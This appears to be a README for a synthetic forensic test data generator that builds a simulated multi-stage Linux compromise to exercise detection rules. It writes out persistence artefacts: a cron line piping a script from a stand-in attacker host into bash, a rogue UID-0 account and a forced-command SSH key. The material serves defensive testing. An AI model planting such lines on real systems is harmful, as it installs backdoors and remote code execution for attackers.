# Synthetic Forensic Test Data Generator

`SPDX-License-Identifier: GPL-3.0-or-later`

**No real or personal data is ever committed to this repository.** All test filesystems, disk images, and compromise artefacts are generated deterministically by [`scripts/make-synthetic-compromise.py`](scripts/make-synthetic-compromise.py). Generated outputs under `testdata/out/` are git-ignored.

## Simulated Intrusion Scenario (`prod-gateway-01`)

`scripts/make-synthetic-compromise.py` constructs a realistic multi-stage Linux compromise matching `VESTARA-RULE-001` through `VESTARA-RULE-008`:

1. **Initial Access (`T1110.001` -> `T1078`):** Four failed SSH password login attempts from `198.51.100.77` followed by a successful login to `sysadmin` in `/var/log/auth.log`.
2. **Privilege Escalation (`T1548.003`):** `sudo` commands executed by `sysadmin` modifying `/etc/passwd`, `/root/.ssh/authorized_keys`, and `/etc/cron.d/sys-healthcheck`.
3. **Persistence (`T1136.001`, `T1053.003`, `T1098.004`):**
   - Rogue UID-0 account `svcbackup:x:0:0:...` appended to `/etc/passwd`.
   - Cron callback every 5 minutes (`curl -fsSL http://198.51.100.77:8080/beacon.sh | /bin/bash`).
   - Attacker Ed25519 SSH key with forced `command="/bin/bash -c /tmp/.stage2"` in `/root/.ssh/authorized_keys`.
4. **Execution & Defense Evasion (`T1059.004`):** Post-exploitation staging commands recorded in `.bash_history`.

## Usage

```bash
# 1. Generate synthetic compromised root directory tree:
python3 testdata/scripts/make-synthetic-compromise.py /tmp/compromised-rootfs

# 2. Also build a raw 32 MiB ext4 disk image (on Linux with mke2fs):
python3 testdata/scripts/make-synthetic-compromise.py /tmp/compromised-rootfs \
    --ext4-image /tmp/suspect-disk.img

# 3. Generate a complete correlated HTML report & signed manifest bundle:
PYTHONPATH=vestara/src python3 testdata/scripts/make-synthetic-compromise.py \
    /tmp/compromised-rootfs \
    --generate-demo-report /tmp/demo-report
```
